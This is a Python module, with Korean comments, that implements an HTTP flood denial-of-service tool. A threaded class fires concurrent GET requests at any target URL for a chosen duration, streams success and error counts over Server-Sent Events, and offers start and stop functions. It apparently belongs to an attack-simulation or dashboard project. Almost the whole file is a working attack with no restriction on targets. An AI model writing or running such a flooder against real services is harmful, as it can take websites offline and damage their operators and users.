# modules/dos_module.py
import requests
import threading
import time
import json
from datetime import datetime
import queue
import logging
from concurrent.futures import ThreadPoolExecutor # 동시 요청을 위한 스레드 풀

logger = logging.getLogger(__name__)

# 전역 변수
_dos_thread = None
_stop_dos_event = threading.Event()
_dos_message_queue = queue.Queue() # SSE 메시지 큐
_is_dos_running = False # DoS 스캐너 상태 플래그
_request_count = 0
_success_count = 0
_error_count = 0

# --- SSE Stream Generator ---
def get_dos_sse_generator():
    """
    SSE (Server-Sent Events) 스트림을 위한 제너레이터 함수.
    클라이언트에게 실시간으로 DoS 데이터를 전송합니다.
    """
    while not _stop_dos_event.is_set():
        try:
            message = _dos_message_queue.get(timeout=1)
            yield f"data: {json.dumps(message)}\n\n"
        except queue.Empty:
            yield ":heartbeat\n\n"
        except Exception as e:
            logger.error(f"SSE generator error: {e}")
            break
    logger.info("DoS SSE generator stopped.")

# --- DoS Scanner Logic ---
class DoSScanner(threading.Thread):
    """
    지정된 URL에 HTTP Flood 공격을 수행하는 스레드.
    """
    def __init__(self, target_url, concurrent_requests, duration, message_queue_ref, stop_event_ref):
        super().__init__()
        self.target_url = target_url
        self.concurrent_requests = concurrent_requests
        self.duration = duration
        self.message_queue = message_queue_ref
        self.stop_event = stop_event_ref
        self.session = requests.Session() # 세션 재사용으로 효율성 증대
        self.lock = threading.Lock() # 카운터 업데이트를 위한 락

    def run(self):
        global _is_dos_running, _request_count, _success_count, _error_count
        _is_dos_running = True
        _request_count = 0
        _success_count = 0
        _error_count = 0

        self._send_status(f"DoS attack started on {self.target_url} with {self.concurrent_requests} concurrent requests for {self.duration} seconds.", "info")
        
        start_time = time.time()
        
        try:
            with ThreadPoolExecutor(max_workers=self.concurrent_requests) as executor:
                futures = []
                while not self.stop_event.is_set() and (time.time() - start_time < self.duration):
                    if len(futures) < self.concurrent_requests:
                        future = executor.submit(self._send_request)
                        futures.append(future)
                    
                    # 완료된 퓨처 제거
                    futures = [f for f in futures if not f.done()]
                    
                    # 너무 빠르게 요청 보내는 것을 방지하기 위해 잠시 대기 (선택 사항)
                    # time.sleep(0.001)

                # 공격 중지 신호가 오거나 시간 경과 시 남아있는 요청 완료 대기 (짧게)
                executor.shutdown(wait=False) # 이미 시간 경과했으니 추가 작업 없이 바로 종료 시도
                
            self._send_status("DoS attack completed/stopped.", "success")

        except Exception as e:
            self._send_status(f"DoS attack failed: {e}", "error")
            logger.error(f"DoS thread error: {e}", exc_info=True)
        finally:
            _is_dos_running = False
            self.message_queue.put({"type": "status", "message": "completed"})
            logger.info("DoS thread finished.")

    def _send_request(self):
        global _request_count, _success_count, _error_count
        if self.stop_event.is_set():
            return

        with self.lock:
            _request_count += 1
        
        start_request_time = time.time()
        status_code = "N/A"
        response_length = "N/A"
        
        try:
            response = self.session.get(self.target_url, timeout=5) # 타임아웃 설정
            status_code = response.status_code
            response_length = len(response.content)
            response.raise_for_status() # 2xx가 아니면 예외 발생
            
            with self.lock:
                _success_count += 1
            self._log_event("HTTP_REQUEST_SUCCESS", {
                "url": self.target_url,
                "status_code": status_code,
                "response_time": f"{(time.time() - start_request_time):.4f}s",
                "response_body_length": response_length
            })
            
        except requests.exceptions.Timeout:
            with self.lock:
                _error_count += 1
            self._log_event("HTTP_REQUEST_TIMEOUT", {
                "url": self.target_url,
                "response_time": f"{(time.time() - start_request_time):.4f}s"
            })
            logger.warning(f"DoS: Request timed out for {self.target_url}")
        except requests.exceptions.ConnectionError:
            with self.lock:
                _error_count += 1
            self._log_event("HTTP_CONNECTION_ERROR", {
                "url": self.target_url,
                "response_time": f"{(time.time() - start_request_time):.4f}s"
            })
            logger.warning(f"DoS: Connection error for {self.target_url}")
        except requests.exceptions.RequestException as e:
            with self.lock:
                _error_count += 1
            self._log_event("HTTP_REQUEST_FAILED", {
                "url": self.target_url,
                "error": str(e),
                "status_code": status_code,
                "response_time": f"{(time.time() - start_request_time):.4f}s"
            })
            logger.warning(f"DoS: Request failed for {self.target_url}: {e}")
        finally:
            # 실시간 카운터 업데이트 전송
            self.message_queue.put({
                "type": "counts_update",
                "data": {
                    "total": _request_count,
                    "success": _success_count,
                    "error": _error_count,
                    "running": _is_dos_running,
                    "timestamp": datetime.now().isoformat()
                }
            })


    def _log_event(self, event_type, details):
        timestamp = datetime.now().isoformat()
        log_entry = {
            "timestamp": timestamp,
            "source_ip": "N/A", # 공격자 IP는 클라이언트에서 가져오기 어려우므로 N/A 또는 서버 IP로
            "attack_type": "DoS",
            "event_type": event_type,
            "details": details
        }
        self.message_queue.put({"type": "log", "data": log_entry})

    def _send_status(self, message, status_type="info"):
        self.message_queue.put({"type": "status", "message": message, "status_type": status_type})
        self._log_event("STATUS_UPDATE", {"message": message, "status_type": status_type})

# --- Public Functions for controlling the scanner ---
def start_dos_scanner(target_url, concurrent_requests, duration):
    """
    DoS 공격을 시작합니다.
    """
    global _dos_thread, _is_dos_running, _stop_dos_event, _dos_message_queue

    if _dos_thread and _dos_thread.is_alive():
        logger.info("DoS scanner is already running.")
        return False, "DoS scanner is already running."

    _stop_dos_event.clear() # 정지 이벤트 초기화
    with _dos_message_queue.mutex: # 큐를 비워서 이전 데이터가 남지 않도록 함
        _dos_message_queue.queue.clear()

    _dos_thread = DoSScanner(target_url, concurrent_requests, duration, _dos_message_queue, _stop_dos_event)
    _dos_thread.start()
    logger.info(f"DoS started for {target_url} with {concurrent_requests} concurrent requests for {duration}s")
    return True, "DoS attack started."

def stop_dos_scanner():
    """
    DoS 공격을 중지합니다.
    """
    global _dos_thread, _is_dos_running, _stop_dos_event
    if _dos_thread and _dos_thread.is_alive():
        _stop_dos_event.set() # 정지 이벤트 설정
        logger.info("DoS stopping signal sent.")
        # 스레드가 실제로 종료될 때까지 잠시 대기 (너무 길게 대기하면 UI 블로킹)
        # _dos_thread.join(timeout=5)
        # if _dos_thread.is_alive():
        #     logger.warning("DoS thread did not terminate in time.")
        return True, "DoS attack stopping."
    else:
        logger.info("DoS scanner is not running.")
        return False, "DoS scanner is not running."

def is_dos_running():
    """
    현재 DoS 스캐너가 실행 중인지 여부를 반환합니다.
    """
    global _is_dos_running
    return _is_dos_running